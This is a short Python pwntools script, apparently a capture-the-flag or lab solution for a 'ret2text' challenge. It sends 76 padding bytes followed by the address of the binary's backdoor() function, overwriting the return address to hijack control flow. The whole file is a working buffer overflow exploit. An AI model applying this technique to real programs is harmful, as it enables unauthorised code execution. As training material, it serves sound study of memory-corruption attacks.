#!/usr/bin/env python3
"""ret2text: overwrite the return address with the existing backdoor()."""

from pwn import p32
from common import prove, start

e, p = start("ret2text")
p.recvuntil(b"input:")
payload = b"A" * 76 + p32(e.symbols["backdoor"])
p.sendline(payload)
prove(p)
